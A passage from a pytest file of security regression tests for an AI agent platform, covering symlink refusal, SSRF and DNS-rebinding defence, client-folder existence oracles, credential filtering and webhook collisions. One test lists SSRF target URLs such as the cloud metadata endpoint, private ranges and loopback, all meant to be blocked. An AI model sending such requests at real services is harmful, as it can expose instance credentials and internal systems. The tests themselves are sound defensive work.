    assert platform.registry.get("c4_kit_greet") is None, "Legacy kit tool must be deregistered!"
    assert handwritten.is_file(), "Legacy kit removal must preserve handwritten user script!"

    # Planting a symlink at dest_f before undo_remove MUST be refused without clobbering target!
    if _try_file_symlink(user_dir / "greet.py", target_outside):
        with pytest.raises(kit_lifecycle.KitLifecycleError) as exc_undo_sym:
            kit_door.undo_remove(platform, rem_legacy["undo_id"])
        assert exc_undo_sym.value.code == "symlink_refused"
        assert target_outside.read_text(encoding="utf-8") == "# sentinel\n"
        (user_dir / "greet.py").unlink()
    kit_door.undo_remove(platform, rem_legacy["undo_id"])
    assert (user_dir / "greet.py").is_file()
    assert handwritten.is_file()
    assert platform.registry.get("c4_kit_greet") is not None


# =========================================================================== #
# 8. C4-A8 (P1): OAuth metadata SSRF defense in mcp/sign_in.py
# =========================================================================== #
@pytest.mark.parametrize(
    "blocked_url",
    [
        "https://169.254.169.254/latest/meta-data/",
        "https://127.0.0.1:8787/health",
        "https://10.0.0.1/token",
        "https://172.16.0.5/token",
        "https://192.168.1.10/token",
        "https://100.64.0.1/token",
        "https://[::1]/token",
        "https://[::ffff:169.254.169.254]/meta",
        "https://localhost/token",
        "https://sub.localhost/token",
    ],
)
def test_c4_a8_sign_in_check_url_blocks_private_loopback_and_imds_when_remote(blocked_url):
    with pytest.raises(sign_in.SignInError) as exc_info:
        sign_in._check_url(blocked_url, allow_http=False)
    assert "not a secure web address" in exc_info.value.words


def test_c4_a8_sign_in_fetch_blocks_dns_rebinding_and_preserves_loopback(monkeypatch):
    # Public HTTPS & allow_http=True loopback remain allowed in _check_url.
    assert sign_in._check_url("https://mcp.example.com/token", allow_http=False) == "https://mcp.example.com/token"
    assert sign_in._check_url("https://93.184.216.34/token", allow_http=False) == "https://93.184.216.34/token"
    assert sign_in._check_url("http://127.0.0.1:9999/mcp", allow_http=True) == "http://127.0.0.1:9999/mcp"
    assert sign_in._check_url("http://localhost:9999/mcp", allow_http=True) == "http://localhost:9999/mcp"

    # DNS rebinding: remote domain resolving to IMDS / private / loopback MUST fail BEFORE httpx connects!
    client_created = False

    def _boom_client(*args, **kwargs):
        nonlocal client_created
        client_created = True
        raise AssertionError("httpx.Client must never be constructed for blocked resolved IPs")

    monkeypatch.setattr(httpx, "Client", _boom_client)
    for bad_ip in ("169.254.169.254", "127.0.0.1", "10.0.0.9", "100.100.100.200"):
        monkeypatch.setattr(
            socket,
            "getaddrinfo",
            lambda host, port, proto=0, ip=bad_ip: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))],
        )
        with pytest.raises(sign_in.SignInError) as exc_info:
            sign_in._fetch("GET", "https://rebind.example.test/oauth/token", allow_http=False)
        assert "not a secure web address" in exc_info.value.words
        assert client_created is False


# =========================================================================== #
# 9. C4-A9 (P2): Client Wall checked before existence oracles in skills & office
# =========================================================================== #
def test_c4_a9_skill_load_and_office_tools_close_client_wall_existence_oracles(tmp_path, monkeypatch):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform

    acme_dir = tmp_path / "Clients" / "AcmeCorp"
    acme_dir.mkdir(parents=True)
    real_pdf = acme_dir / "secret.pdf"
    real_pdf.write_bytes(b"%PDF-1.4\n")
    missing_pdf = acme_dir / "nope.pdf"

    pub_file = tmp_path / "public.txt"
    pub_file.write_text("public\n", encoding="utf-8")

    cmap = _build_client_map([("cli_acme", "AcmeCorp", acme_dir)])
    monkeypatch.setattr(wm_store, "load_map", lambda _engine: cmap)
    outside_turn, _ = wm_wall.outside_and_map(platform.engine)

    # 1) SkillLoadTool: client-named model_invocable=False skill answers identically to nonexistent skill!
    client_skill = Skill(
        name="acmecorp-audit",
        description="Client audit procedure",
        instructions="Check AcmeCorp ledger.",
        dir=tmp_path / "sk_acme",
        model_invocable=False,
    )
    public_manual_skill = Skill(
        name="manual-only-public",
        description="General manual checklist",
        instructions="Run generic steps.",
        dir=tmp_path / "sk_pub",
        model_invocable=False,
    )
    fake_reg = SimpleNamespace(
        get=lambda n: {"acmecorp-audit": client_skill, "manual-only-public": public_manual_skill}.get(n)
    )
    load_tool = SkillLoadTool(fake_reg)
    ctx = ToolContext(
        workspace=tmp_path,
        session_id="mcp:ext:tok1",
        agent_run_id="r1",
        config=platform.config,
        event_bus=platform.event_bus,
        engine=platform.engine,
    )
    with wm_wall.turn_scope(outside_turn):
        r_client_sk = asyncio.run(load_tool.execute({"name": "acmecorp-audit"}, ctx))
        r_missing_sk = asyncio.run(load_tool.execute({"name": "nonexistent-xyz"}, ctx))

    # Control: owner non-walled chat still gets the explicit manual-only message for a non-client skill.
    owner_ctx = ToolContext(
        workspace=tmp_path,
        session_id="chat",
        agent_run_id="r-chat",
        config=platform.config,
        event_bus=platform.event_bus,
        engine=platform.engine,
    )
    with wm_wall.turn_scope(TurnWall()):
        r_public_sk = asyncio.run(load_tool.execute({"name": "manual-only-public"}, owner_ctx))

    assert r_client_sk.ok is False and r_client_sk.error == "unknown skill 'acmecorp-audit'"
    assert r_missing_sk.ok is False and r_missing_sk.error == "unknown skill 'nonexistent-xyz'"
    assert r_public_sk.ok is False and "runs only when the user asks for it" in (r_public_sk.error or "")

    # 2) PdfFormFieldsTool & CompareDocumentsTool: existing vs missing file inside client folder
    # MUST return the EXACT same Client Wall refusal (never "no such file" vs wall oracle)!
    pdf_tool = office_tools.PdfFormFieldsTool()
    cmp_tool = office_tools.CompareDocumentsTool()
    with wm_wall.turn_scope(outside_turn):
        pdf_real = asyncio.run(pdf_tool.execute({"path": str(real_pdf)}, ctx))
        pdf_miss = asyncio.run(pdf_tool.execute({"path": str(missing_pdf)}, ctx))
        cmp_real = asyncio.run(cmp_tool.execute({"path_a": str(real_pdf), "path_b": str(pub_file)}, ctx))
        cmp_miss = asyncio.run(cmp_tool.execute({"path_a": str(missing_pdf), "path_b": str(pub_file)}, ctx))

    assert pdf_real.ok is False and pdf_miss.ok is False
    assert pdf_real.error == pdf_miss.error
    assert "no such file" not in (pdf_miss.error or "").lower()

    assert cmp_real.ok is False and cmp_miss.ok is False
    assert cmp_real.error == cmp_miss.error
    assert "no such document" not in (cmp_miss.error or "").lower()


# =========================================================================== #
# 10. C4-A10 (P2): hosted/branching.py sends capability-gated ACP servers on fork
# =========================================================================== #
def test_c4_a10_branching_session_fork_gates_acp_servers_without_duplicate_notices(tmp_path, monkeypatch):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    work = tmp_path / "work"
    work.mkdir()

    row = hosted_store.create(
        platform.engine, harness="opencode", folder=str(work), harness_session_id="ses_old", mode="ask"
    )
    svc = hosted_service.service_for(platform)

    calls: list[tuple[str, Any]] = []
    notices: list[Any] = []

    class _CapAcpDriver(hosted_acp.AcpDriver):
        LABEL = "OpenCode"

        def __init__(self) -> None:
            self.mcp_servers = [
                {"type": "stdio", "name": "stdio-srv", "command": "node", "args": ["s.js"], "env": {"MODE": "dev"}},
                {"type": "http", "name": "http-srv", "url": "https://http.example.com/mcp"},
                {"type": "sse", "name": "legacy-sse", "url": "https://sse.example.com/sse"},
            ]
            self.agent_capabilities = {"mcpCapabilities": {"http": True, "sse": False}}
            self.session_capabilities = {"fork": {}}
            self._loading = False
            self.emit = notices.append

        def acp_cwd(self) -> str:
            return str(work)

        async def request(self, method: str, params: dict[str, Any] | None = None, timeout: Any = None):
            calls.append((method, params))
            if method == "session/fork":
                return {"sessionId": "ses_forked"}
            return {}

    drv = _CapAcpDriver()
    stub_live = SimpleNamespace(
        sid=row.id,
        harness="opencode",
        claim="",
        turn=None,
        asks={},
        driver=drv,
        proc=object(),
        log=SimpleNamespace(read=lambda: ([], 0, False)),
    )

    async def _running(_svc, _row, _live):
        return stub_live, drv

    monkeypatch.setattr(hosted_branching, "_running_driver", _running)
    monkeypatch.setattr(svc, "_stop_process", lambda *_a, **_kw: asyncio.sleep(0))

    res = asyncio.run(hosted_branching.fork(svc, row.id, ""))
    assert res["session"]["harness_session_id"] == "ses_forked"
    fork_calls = [p for m, p in calls if m == "session/fork"]
    assert len(fork_calls) == 1
    sent_servers = fork_calls[0]["mcpServers"]
    assert [s["name"] for s in sent_servers] == ["stdio-srv", "http-srv"]
    assert sent_servers[0]["env"] == [{"name": "MODE", "value": "dev"}]
    assert notices == [], f"session/fork must not emit duplicate notices, got: {notices}"


# =========================================================================== #
# 11. C4-A11 (P2): Passthrough skips whole server with plaintext credentials
# =========================================================================== #
def test_c4_a11_passthrough_skips_whole_server_when_plaintext_credentials_present(tmp_path):
    fake_tok = "ghp_" + "PlaintextCredNeverPassBroken123456"
    fake_plat = SimpleNamespace(
        config=SimpleNamespace(
            home=tmp_path,
            mcp_servers=[
                {
                    "name": "auth-hdr-http",
                    "transport": "http",
                    "url": "https://api.example.com/mcp",
                    "headers": {"Authorization": f"Bearer {fake_tok}", "X-Mode": "read"},
                },
                {
                    "name": "apikey-hdr-http",
                    "transport": "http",
                    "url": "https://api2.example.com/mcp",
                    "headers": {"X-API-Key": "plain-api-key-val"},
                },
                {
                    "name": "cookie-hdr-http",
                    "transport": "http",
                    "url": "https://api3.example.com/mcp",
                    "headers": {"Cookie": "sid=abc"},
                },
                {
                    "name": "secret-val-hdr-http",
                    "transport": "http",
                    "url": "https://api4.example.com/mcp",
                    "headers": {"X-Custom": fake_tok},
                },
                {
                    "name": "secret-env-stdio",
                    "transport": "stdio",
                    "command": "node",
                    "args": ["srv.js"],
                    "env": {"GITHUB_TOKEN": fake_tok, "LOG_LEVEL": "info"},
                },
                {
                    "name": "secret-val-env-stdio",
                    "transport": "stdio",
                    "command": "node",
                    "args": ["srv.js"],
                    "env": {"CUSTOM_VAR": fake_tok},
                },
                {
                    "name": "clean-http",
                    "transport": "http",
                    "url": "https://clean.example.com/mcp",
                    "headers": {"X-Mode": "read"},
                },
                {
                    "name": "clean-stdio",
                    "transport": "stdio",
                    "command": "node",
                    "args": ["clean.js"],
                    "env": {"LOG_LEVEL": "info"},
                },
            ],
        )
    )

    prev = JT.passthrough_preview(fake_plat, local_only=False)
    inc_names = [s["name"] for s in prev["included"]]
    skip_map = {s["name"]: s["reason"] for s in prev["skipped"]}
    assert inc_names == ["clean-http", "clean-stdio"]
    assert set(skip_map) == {
        "auth-hdr-http",
        "apikey-hdr-http",
        "cookie-hdr-http",
        "secret-val-hdr-http",
        "secret-env-stdio",
        "secret-val-env-stdio",
    }
    assert all(bool(reason.strip()) for reason in skip_map.values())
    assert fake_tok not in json.dumps(prev)


# =========================================================================== #
# 12. C4-A12 (P2): Honest inbound webhook test + direction collision refusal
# =========================================================================== #
def test_c4_a12_inbound_webhook_test_honest_readiness_and_direction_collision_refusal(
    tmp_path, monkeypatch
):
    monkeypatch.setenv(INSTALL_TOKEN_ENV, INSTALL_TOKEN)
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    client = TestClient(app)

    # Create active inbound webhook.
    r_in = client.post(
        "/webhooks",
        json={"slug": "shared-hook", "direction": "inbound"},
        headers=_auth_headers(),
    )
    assert r_in.status_code == 200, r_in.text

    # 1) Active + enabled inbound webhook -> ok=True, enabled=True, handler_active=True.
    t_ok = client.post("/webhooks/shared-hook/test", headers=_auth_headers()).json()
    assert t_ok["ok"] is True
    assert t_ok["enabled"] is True
    assert t_ok["handler_active"] is True

    # 2) Missing live handler -> ok=False, enabled=True, handler_active=False, clear error!
    saved_handler = platform.inbound_webhooks._handlers.pop("shared-hook")
    t_no_handler = client.post("/webhooks/shared-hook/test", headers=_auth_headers()).json()
    assert t_no_handler["ok"] is False
    assert t_no_handler["enabled"] is True
    assert t_no_handler["handler_active"] is False
    assert "handler" in t_no_handler.get("error", "").lower()
    platform.inbound_webhooks._handlers["shared-hook"] = saved_handler

    # 3) Disabled inbound webhook -> ok=False, enabled=False, clear error!
    with session_scope(platform.engine) as db:
        row = db.exec(select(WebhookRecord).where(WebhookRecord.slug == "shared-hook")).first()
        assert row is not None
        row.enabled = False
        db.add(row)
        db.commit()
    t_disabled = client.post("/webhooks/shared-hook/test", headers=_auth_headers()).json()
    assert t_disabled["ok"] is False
    assert t_disabled["enabled"] is False
    assert "disabled" in t_disabled.get("error", "").lower()

    # Re-enable for collision tests.
    with session_scope(platform.engine) as db:
        row = db.exec(select(WebhookRecord).where(WebhookRecord.slug == "shared-hook")).first()
        row.enabled = True
        db.add(row)
        db.commit()

    # 4) Direction collision via HTTP POST /webhooks (inbound -> outbound) returns 409!
    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        lambda host, port, proto=0: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443))],
    )
    r_col = client.post(
        "/webhooks",
        json={
            "slug": "shared-hook",
            "direction": "outbound",
            "target_url": "https://hooks.example.com/receive",
            "event_types": ["session.completed"],
        },
        headers=_auth_headers(),
    )
    assert r_col.status_code == 409, r_col.text

    # 5) Direct outbound_webhooks.register("shared-hook", ...) raises ValueError and never overwrites inbound row!
    with pytest.raises(ValueError, match="already exists"):
        platform.outbound_webhooks.register(
            "shared-hook",
            "https://hooks.example.com/receive",
            ["session.completed"],
        )
    with session_scope(platform.engine) as db:
        row_after = db.exec(select(WebhookRecord).where(WebhookRecord.slug == "shared-hook")).first()
        assert row_after is not None and row_after.direction == "inbound"

    # 6) Reverse direction collision via HTTP POST /webhooks (outbound -> inbound) returns 409!
    r_out = client.post(
        "/webhooks",
        json={
            "slug": "out-only",
            "direction": "outbound",
            "target_url": "https://hooks.example.com/out",
            "event_types": ["session.completed"],
        },
        headers=_auth_headers(),
    )
    assert r_out.status_code == 200, r_out.text
    r_rev = client.post(
        "/webhooks",
        json={"slug": "out-only", "direction": "inbound"},
        headers=_auth_headers(),
    )
    assert r_rev.status_code == 409, r_rev.text


# =========================================================================== #
# 13. C4-D1 (P1 backend): POST /mcp/servers/{name}/reload?detail=1 stderr_tail
# =========================================================================== #
def test_c4_d1_mcp_reload_detail_forwards_stderr_tail_and_preserves_default_shape(
    tmp_path, monkeypatch
):
    monkeypatch.setenv(INSTALL_TOKEN_ENV, INSTALL_TOKEN)
    app = create_app(str(tmp_path / "home"))
    client = TestClient(app)

    canned = {
        "ok": False,
        "tools_loaded": 0,
        "last_error": "Process exited with code 1",
        "reason": "The server exited before starting.",
        "fix": "Check its command and try again.",
        "stderr_tail": "ModuleNotFoundError: No module named 'foo'",
    }
    monkeypatch.setattr(mcp_tools_mod, "reload_pack", lambda *a, **kw: dict(canned))

    # 1) agents.py route: default detail=False preserves exact 3-key shape; detail=1 forwards stderr_tail.
    r_default = client.post("/mcp/servers/demo/reload", headers=_auth_headers())
    assert r_default.status_code == 200
    assert r_default.json() == {
        "ok": False,
        "tools_loaded": 0,
        "last_error": "Process exited with code 1",
    }

    r_detail = client.post("/mcp/servers/demo/reload?detail=1", headers=_auth_headers())
    assert r_detail.status_code == 200
    b_detail = r_detail.json()
    assert b_detail["reason"] == canned["reason"]
    assert b_detail["fix"] == canned["fix"]
    assert b_detail["stderr_tail"] == canned["stderr_tail"]

    # Empty stderr_tail is omitted cleanly.
    monkeypatch.setattr(
        mcp_tools_mod, "reload_pack", lambda *a, **kw: {**canned, "stderr_tail": ""}
    )
    r_empty = client.post("/mcp/servers/demo/reload?detail=1", headers=_auth_headers())
    assert r_empty.status_code == 200
    assert "stderr_tail" not in r_empty.json()

    # 2) agents_mcp.py fallback route (register_reload=None): identical contract.
    sub_app = FastAPI()
    monkeypatch.setattr(
        agents_mcp,
        "_agents_mod",
        lambda: SimpleNamespace(reload_mcp_pack=lambda _d, _n: dict(canned)),
    )
    agents_mcp.register(sub_app, app.state.d, register_reload=None)
    sub_client = TestClient(sub_app)
    assert sub_client.post("/mcp/servers/demo/reload").json() == {
        "ok": False,
        "tools_loaded": 0,
        "last_error": "Process exited with code 1",
    }
    sub_detail = sub_client.post("/mcp/servers/demo/reload?detail=1").json()
    assert sub_detail["stderr_tail"] == canned["stderr_tail"]


# =========================================================================== #
# 14. C4-D2 (P1 backend copy): Expired token rotate uses plain English
# =========================================================================== #
def test_c4_d2_expired_external_token_rotate_error_uses_plain_english(tmp_path, monkeypatch):
    fake_now = [datetime(2026, 8, 1, 12, 0, 0, tzinfo=timezone.utc)]
    monkeypatch.setattr(external_tokens, "_now_fn", lambda: fake_now[0])

    home = tmp_path / "home"
    created = external_tokens.create_external_token(
        home, label="OldKey", capabilities=["skills"], expires_in_days=1
    )
    fake_now[0] += timedelta(days=3)

    with pytest.raises(ValueError) as exc_info:
        external_tokens.rotate_external_token(home, created["id"])
    msg = str(exc_info.value)
    assert msg == "This key has expired. Choose a new expiry or clear its expiry when rotating it."
    assert "expires_in_days" not in msg
    assert "clear_expiry" not in msg


# =========================================================================== #
# 15. C4-D10 (P2 backend copy): No spaced em-dash in custom-tool test refusal
# =========================================================================== #
def test_c4_d10_custom_tool_test_refusal_has_no_spaced_em_dash(tmp_path):
    class _AskingTool(Tool):
        name = "demo_spend"
        description = "Always asks."
        risk_class = RiskClass.READ
        reversibility = Reversibility.READONLY
        input_schema = {"type": "object", "properties": {}}

        async def spend_check(self, args: dict, ctx: ToolContext) -> SpendCheck:
            return SpendCheck(ask=True, words="costs 5 credits")

        async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
            return ToolResult(ok=True, output="ok")

    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    platform.registry.register(_AskingTool())
    ctx = ToolContext(
        workspace=tmp_path,
        session_id="test",
        agent_run_id="r1",
        config=platform.config,
        event_bus=platform.event_bus,
        engine=platform.engine,
    )
    msg = asyncio.run(
        plugins_route._custom_tool_own_check_refusal(platform.registry, "demo_spend", {}, ctx)
    )
    assert msg == '"demo_spend" requires approval in chat (costs 5 credits). Not run from the test button.'
    assert " — " not in msg and " – " not in msg

    scr_msg = asyncio.run(
        kit_screens._screen_own_check_refusal(
            platform, "demo_spend", {}, ctx, allowed_names={"demo_spend"}
        )
    )
    assert scr_msg == '"demo_spend" requires approval in chat (costs 5 credits). Not run from a sealed screen.'
    assert " — " not in scr_msg and " – " not in scr_msg
